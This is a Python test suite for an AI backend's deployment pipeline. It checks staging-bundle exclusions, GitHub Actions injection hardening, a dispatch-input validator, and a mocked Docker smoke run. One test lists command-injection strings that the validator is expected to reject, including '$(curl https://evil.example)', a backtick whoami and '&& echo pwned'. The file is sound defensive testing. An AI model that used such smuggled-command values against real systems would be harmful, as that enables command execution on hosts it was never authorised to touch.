"""
tests/test_phase_2_9_3_5_docker_rc_and_workflow_security.py
Moon AI — Phase 2.9.3.5 Docker Release Candidate, Container Smoke Runner & Workflow Security Tests.

Covers:
  1. Exact HF Space staging bundle invariants (`Dockerfile`, `README.md`, FastAPI runtime,
     `datasets/staging/` & `pending_review_queue.jsonl` excluded, checkpoints/.env/frontend/tests
     excluded, secret scan = 0) and fail-closed `verify_staged_bundle_dir()` enforcement.
  2. GitHub Actions injection hardening across `.github/workflows/sync_to_hf.yml` and
     `.github/workflows/ci.yml`: ZERO `${{ ... }}` expressions inside any `run:` block; all
     `inputs.*` and `github.*` values passed strictly through step `env:` mappings.
  3. Fail-closed `scripts/verify_hf_dispatch_env.py` enforcement against shell-injection payloads,
     newlines/control chars, unapproved branches, arbitrary `space_repo` overrides, bad commit
     SHAs, missing `DEPLOY_HF_DOCKER`, and invalid `dry_run` values.
  4. CI `docker-release-candidate` job structure + offline end-to-end execution of
     `scripts/verify_docker_rc_container.py` against a live ephemeral local HTTP server +
     mocked `docker` CLI verifying non-root UID 1000, port 7860, `MODEL_NOT_READY`, read-only
     `/api/dataset/progress` (`training_locked=True`, `authorized_by_prem=False`), fail-closed
     auth (`401`/`503`), strict CORS, zero checkpoints, and container log dump on failure.
  5. Production configuration contract alignment across `Dockerfile`, `webapp/main.py`,
     Clerk auth, CORS, runbooks, and `AUTHORIZED_BY_PREM = False`.
"""
from __future__ import annotations

import http.server
import json
import os
import re
import shutil
import socketserver
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest.mock import patch

import yaml

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)

import core.policy as policy_mod  # noqa: E402
import scripts.stage_hf_space as stager  # noqa: E402
import scripts.verify_docker_rc_container as rc_smoke  # noqa: E402
import scripts.verify_hf_dispatch_env as dispatch_gate  # noqa: E402


class _MockRCBackendHandler(http.server.BaseHTTPRequestHandler):
    """Lightweight offline HTTP handler modeling the Docker container endpoints for smoke-runner verification."""

    def log_message(self, format, *args):  # noqa: A002
        return None

    def _send_json(self, code: int, obj: dict, headers: dict | None = None):
        payload = json.dumps(obj).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(payload)

    def do_OPTIONS(self):  # noqa: N802
        origin = self.headers.get("Origin")
        cors_port = self.server.cors_port
        if self.server.server_address[1] == cors_port and origin == "https://moon-ai.vercel.app":
            self._send_json(
                200,
                {},
                headers={
                    "Access-Control-Allow-Origin": "https://moon-ai.vercel.app",
                    "Access-Control-Allow-Credentials": "true",
                },
            )
            return
        self._send_json(400, {"detail": "CORS preflight rejected"})

    def do_GET(self):  # noqa: N802
        origin = self.headers.get("Origin")
        extra_headers = {}
        if self.server.server_address[1] == self.server.cors_port and origin == "https://moon-ai.vercel.app":
            extra_headers["Access-Control-Allow-Origin"] = "https://moon-ai.vercel.app"
            extra_headers["Access-Control-Allow-Credentials"] = "true"

        if self.path == "/api/health":
            self._send_json(
                200,
                {
                    "status": "ok",
                    "model_status": "MODEL_NOT_READY",
                    "checkpoint_exists": False,
                    "model_loaded": False,
                    "is_sovereign_ready": False,
                },
                headers=extra_headers,
            )
            return

        if self.path == "/api/model-info":
            self._send_json(200, {"model_type": "moon-chat-pilot-v0", "model_status": "MODEL_NOT_READY"})
            return

        if self.path == "/api/dataset/progress":
            self._send_json(
                200,
                {
                    "read_only": True,
                    "training_locked": True,
                    "authorized_by_prem": False,
                    "review_queue": {"pending_review_count": 0},
                    "current_approved_production": {"total_records": 22},
                },
            )
            return

        if self.path == "/api/sessions":
            auth = self.headers.get("Authorization", "")
            if not auth:
                self._send_json(401, {"detail": "Authentication required."})
            elif self.server.server_address[1] == self.server.cors_port:
                self._send_json(401, {"detail": "JWT alg='none' rejected."})
            else:
                self._send_json(503, {"detail": "CLERK_ISSUER is required in production mode."})
            return

        self._send_json(404, {"detail": "Not found"})

    def do_POST(self):  # noqa: N802
        if self.path == "/api/dataset/progress":
            self._send_json(405, {"detail": "Method Not Allowed"})
            return
        if self.path in ("/api/chat", "/api/self-train"):
            self._send_json(401, {"detail": "Authentication required."})
            return
        self._send_json(404, {"detail": "Not found"})


class _ThreadingTCPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True


class TestPhase2935DockerRCAndWorkflowSecurity(unittest.TestCase):
    """Phase 2.9.3.5 release-candidate verification suite."""

    @classmethod
    def setUpClass(cls):
        cls.tmp_dir = tempfile.mkdtemp(prefix="moon_phase_2_9_3_5_")

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp_dir, ignore_errors=True)

    def test_01_staged_hf_bundle_invariants_and_strict_exclusions(self):
        """Staged HF bundle matches production Dockerfile expectations and blocks staging/secrets/weights."""
        bundle_dir = os.path.join(self.tmp_dir, "hf_bundle_clean")
        res = stager.validate_and_stage_hf_space(source_root=PROJECT_ROOT, output_dir=bundle_dir, dry_run=False)
        self.assertEqual(res["secret_findings"], 0)
        self.assertEqual(res["frontmatter_sdk"], "docker")
        self.assertEqual(res["frontmatter_app_port"], 7860)

        rc_smoke.verify_staged_bundle_dir(bundle_dir)

        staged = set(res["staged_files"])
        self.assertFalse(any(p.startswith("datasets/staging/") for p in staged))
        self.assertNotIn("datasets/staging/pending_review_queue.jsonl", staged)
        self.assertFalse((Path(bundle_dir) / "datasets" / "staging").exists())
        self.assertFalse((Path(bundle_dir) / ".env").exists())
        self.assertFalse((Path(bundle_dir) / "app.py").exists())
        self.assertFalse((Path(bundle_dir) / "frontend").exists())

        # Verify stager runs cleanly in bare stdlib Python without third-party cryptography/urllib3 installed
        bare_probe = (
            "import sys; "
            "sys.modules['cryptography'] = None; "
            "sys.modules['urllib3'] = None; "
            "import scripts.stage_hf_space as s; "
            "res = s.validate_and_stage_hf_space(dry_run=True); "
            "assert res['secret_findings'] == 0 and res['staged_file_count'] > 50"
        )
        proc = subprocess.run(
            [sys.executable, "-c", bare_probe],
            cwd=PROJECT_ROOT,
            capture_output=True,
            text=True,
            timeout=30,
        )
        self.assertEqual(proc.returncode, 0, f"Bare-stdlib stager failed: {proc.stderr}")

        # Verify bundle checker fails closed if forbidden files appear
        dirty_bundle = os.path.join(self.tmp_dir, "hf_bundle_dirty")
        shutil.copytree(bundle_dir, dirty_bundle)
        (Path(dirty_bundle) / "datasets" / "staging").mkdir(parents=True, exist_ok=True)
        (Path(dirty_bundle) / "datasets" / "staging" / "pending_review_queue.jsonl").write_text("{}", encoding="utf-8")
        with self.assertRaises(rc_smoke.ContainerSmokeError):
            rc_smoke.verify_staged_bundle_dir(dirty_bundle)

    def test_02_workflows_contain_zero_template_interpolation_inside_shell_run_scripts(self):
        """sync_to_hf.yml and ci.yml never interpolate ${{ ... }} expressions inside shell run scripts."""
        for wf_rel in (".github/workflows/sync_to_hf.yml", ".github/workflows/ci.yml"):
            wf_path = Path(PROJECT_ROOT, wf_rel)
            wf = yaml.safe_load(wf_path.read_text(encoding="utf-8"))
            jobs = wf.get("jobs", {})
            for job_name, job_def in jobs.items():
                for idx, step in enumerate(job_def.get("steps", [])):
                    run_cmd = step.get("run")
                    if run_cmd:
                        self.assertNotIn(
                            "${{",
                            run_cmd,
                            f"Script injection hazard: found '${{{{' in {wf_rel} job '{job_name}' step #{idx}",
                        )

        sync_wf = yaml.safe_load(Path(PROJECT_ROOT, ".github/workflows/sync_to_hf.yml").read_text(encoding="utf-8"))
        triggers = sync_wf.get("on") or sync_wf.get(True) or {}
        self.assertIn("workflow_dispatch", triggers)
        self.assertNotIn("push", triggers)
        self.assertNotIn("space_repo", triggers["workflow_dispatch"]["inputs"])

        for job_key in ("validate-and-stage", "deploy-to-hf-space"):
            steps = sync_wf["jobs"][job_key]["steps"]
            gate_steps = [s for s in steps if "verify_hf_dispatch_env.py" in str(s.get("run", ""))]
            self.assertEqual(len(gate_steps), 1, f"Expected env-hardened gate step in {job_key}")
            step_env = gate_steps[0].get("env", {})
            for key in (
                "INPUT_SOURCE_BRANCH",
                "INPUT_EXPECTED_COMMIT_SHA",
                "INPUT_DRY_RUN",
                "INPUT_CONFIRM_DEPLOY",
                "ACTUAL_BRANCH",
                "ACTUAL_SHA",
            ):
                self.assertIn(key, step_env)

    def test_03_dispatch_gate_validator_blocks_injection_and_malformed_inputs(self):
        """verify_hf_dispatch_env.py rejects injection payloads, wrong branches, bad SHAs, and missing confirmation."""
        valid_sha = "301c45775e966bf6c50b24ce633491911b3091fe"
        base_env = {
            "APPROVED_HF_SPACE_REPO": "a7006418/moon-ai-backend",
            "APPROVED_SOURCE_BRANCH": "feature/phase-2-7-5-training-lock-audit-closure",
            "ACTUAL_BRANCH": "feature/phase-2-7-5-training-lock-audit-closure",
            "ACTUAL_SHA": valid_sha,
            "INPUT_SOURCE_BRANCH": "feature/phase-2-7-5-training-lock-audit-closure",
            "INPUT_EXPECTED_COMMIT_SHA": "",
            "INPUT_DRY_RUN": "true",
            "INPUT_CONFIRM_DEPLOY": "",
        }

        # Valid dry-run and valid live deploy pass
        dry_res = dispatch_gate.validate_hf_dispatch_env(base_env)
        self.assertTrue(dry_res["dry_run"])

        live_env = {
            **base_env,
            "INPUT_DRY_RUN": "false",
            "INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER",
            "INPUT_EXPECTED_COMMIT_SHA": valid_sha[:7],
        }
        live_res = dispatch_gate.validate_hf_dispatch_env(live_env)
        self.assertFalse(live_res["dry_run"])
        self.assertEqual(live_res["pinned_sha"], valid_sha[:7])

        # Injection-shaped & invalid cases must ALL fail closed
        adversarial_cases = [
            {"INPUT_SOURCE_BRANCH": "feature/phase-2-7-5-training-lock-audit-closure; id"},
            {"INPUT_SOURCE_BRANCH": "$(curl https://evil.example)"},
            {"INPUT_EXPECTED_COMMIT_SHA": "301c457`whoami`"},
            {"INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER && echo pwned"},
            {"INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER\nid"},
            {"INPUT_DRY_RUN": "true; ls"},
            {"INPUT_DRY_RUN": "false", "INPUT_CONFIRM_DEPLOY": "", "INPUT_EXPECTED_COMMIT_SHA": valid_sha[:7]},
            {"INPUT_DRY_RUN": "false", "INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER", "INPUT_EXPECTED_COMMIT_SHA": ""},
            {"INPUT_DRY_RUN": "false", "INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER", "INPUT_EXPECTED_COMMIT_SHA": "301c45"},
            {"INPUT_DRY_RUN": "false", "INPUT_CONFIRM_DEPLOY": "DEPLOY_HF_DOCKER", "INPUT_EXPECTED_COMMIT_SHA": "deadbeef12"},
            {"ACTUAL_BRANCH": "main"},
            {"INPUT_SOURCE_BRANCH": "main"},
            {"APPROVED_HF_SPACE_REPO": "attacker/other-space"},
            {"INPUT_SPACE_REPO": "attacker/override"},
        ]
        for bad_patch in adversarial_cases:
            with self.assertRaises(dispatch_gate.DispatchGateError, msg=f"Failed to reject adversarial patch: {bad_patch}"):
                dispatch_gate.validate_hf_dispatch_env({**base_env, **bad_patch})

    def test_04_ci_docker_rc_job_contract_and_smoke_runner_execution(self):
        """ci.yml defines docker-release-candidate without registry push, and smoke runner validates container state."""
        ci_text = Path(PROJECT_ROOT, ".github", "workflows", "ci.yml").read_text(encoding="utf-8")
        ci_wf = yaml.safe_load(ci_text)

        self.assertIn("docker-release-candidate", ci_wf["jobs"])
        rc_job = ci_wf["jobs"]["docker-release-candidate"]
        rc_runs = "\n".join(str(s.get("run", "")) for s in rc_job.get("steps", []))
        self.assertIn("scripts/stage_hf_space.py --output-dir /tmp/hf_space_bundle", rc_runs)
        self.assertIn("docker build -t moon-ai-backend:rc /tmp/hf_space_bundle", rc_runs)
        self.assertIn("scripts/verify_docker_rc_container.py --image moon-ai-backend:rc --bundle-dir /tmp/hf_space_bundle", rc_runs)
        self.assertNotIn("docker push", ci_text.lower())
        self.assertNotIn("huggingface_hub", ci_text.lower())
        self.assertNotIn("upload_folder", ci_text.lower())

        # Run verify_docker_rc_container against two local loopback HTTP servers + mocked docker CLI
        bundle_dir = os.path.join(self.tmp_dir, "rc_runner_bundle")
        stager.validate_and_stage_hf_space(source_root=PROJECT_ROOT, output_dir=bundle_dir, dry_run=False)

        srv_default = _ThreadingTCPServer(("127.0.0.1", 0), _MockRCBackendHandler)
        srv_cors = _ThreadingTCPServer(("127.0.0.1", 0), _MockRCBackendHandler)
        port_default = srv_default.server_address[1]
        port_cors = srv_cors.server_address[1]
        srv_default.cors_port = port_cors
        srv_cors.cors_port = port_cors

        t1 = threading.Thread(target=srv_default.serve_forever, daemon=True)
        t2 = threading.Thread(target=srv_cors.serve_forever, daemon=True)
        t1.start()
        t2.start()

        docker_cmds = []

        def _fake_subprocess_run(cmd, capture_output=True, text=True, timeout=120):
            del capture_output, text, timeout
            docker_cmds.append(list(cmd))
            if cmd[:2] == ["docker", "inspect"]:
                return subprocess.CompletedProcess(cmd, 0, stdout="true\n", stderr="")
            if cmd[:2] == ["docker", "exec"] and cmd[3:] == ["id", "-u"]:
                return subprocess.CompletedProcess(cmd, 0, stdout="1000\n", stderr="")
            if cmd[:2] == ["docker", "exec"] and cmd[3:] == ["id", "-un"]:
                return subprocess.CompletedProcess(cmd, 0, stdout="user\n", stderr="")
            if cmd[:2] == ["docker", "logs"]:
                return subprocess.CompletedProcess(cmd, 0, stdout="INFO: Uvicorn running on http://0.0.0.0:7860\n", stderr="")
            return subprocess.CompletedProcess(cmd, 0, stdout="OK\n", stderr="")

        try:
            # Patch port mapping for second container to match srv_cors port
            orig_http_req = rc_smoke._http_request

            def _port_routed_http(host, port, method, path, **kwargs):
                mapped = port_cors if port == port_default + 1 else port
                return orig_http_req(host, mapped, method, path, **kwargs)

            with patch("scripts.verify_docker_rc_container.subprocess.run", side_effect=_fake_subprocess_run), patch(
                "scripts.verify_docker_rc_container._http_request", side_effect=_port_routed_http
            ):
                smoke_res = rc_smoke.run_container_smoke_tests(
                    image="moon-ai-backend:rc",
                    bundle_dir=bundle_dir,
                    host_port=port_default,
                )
            self.assertEqual(smoke_res["uid"], "1000")
            self.assertEqual(smoke_res["health"]["model_status"], "MODEL_NOT_READY")
            self.assertTrue(any(c[:2] == ["docker", "rm"] for c in docker_cmds))
            self.assertFalse(any(c[:2] == ["docker", "push"] for c in docker_cmds))
        finally:
            srv_default.shutdown()
            srv_default.server_close()
            srv_cors.shutdown()
            srv_cors.server_close()

    def test_05_production_contract_and_sovereign_policy_invariants_preserved(self):
        """Production CORS, Clerk auth, Dockerfile non-root setup, runbooks, and AUTHORIZED_BY_PREM=False hold."""
        self.assertFalse(policy_mod.AUTHORIZED_BY_PREM)
        self.assertEqual(policy_mod.get_active_policy(), "STRICT_SOVEREIGN_RANDOM_INIT_ONLY")

        dockerfile = Path(PROJECT_ROOT, "Dockerfile").read_text(encoding="utf-8")
        self.assertIn("MOON_ENV=production", dockerfile)
        self.assertIn("USER user", dockerfile)
        self.assertIn("EXPOSE 7860", dockerfile)

        fe_env_ex = Path(PROJECT_ROOT, "frontend", ".env.example").read_text(encoding="utf-8")
        self.assertFalse(re.search(r"VITE_.*(?:DATABASE_URL|HF_TOKEN|SECRET|PRIVATE_KEY|sk_live|sk_test)", fe_env_ex))

        runbook = Path(PROJECT_ROOT, "docs", "HUGGINGFACE_DOCKER_DEPLOYMENT_RUNBOOK.md").read_text(encoding="utf-8")
        self.assertIn("MOON_CORS_ORIGINS", runbook)
        self.assertIn("CLERK_ISSUER", runbook)
        self.assertIn("DEPLOY_HF_DOCKER", runbook)


if __name__ == "__main__":
    unittest.main(verbosity=2)
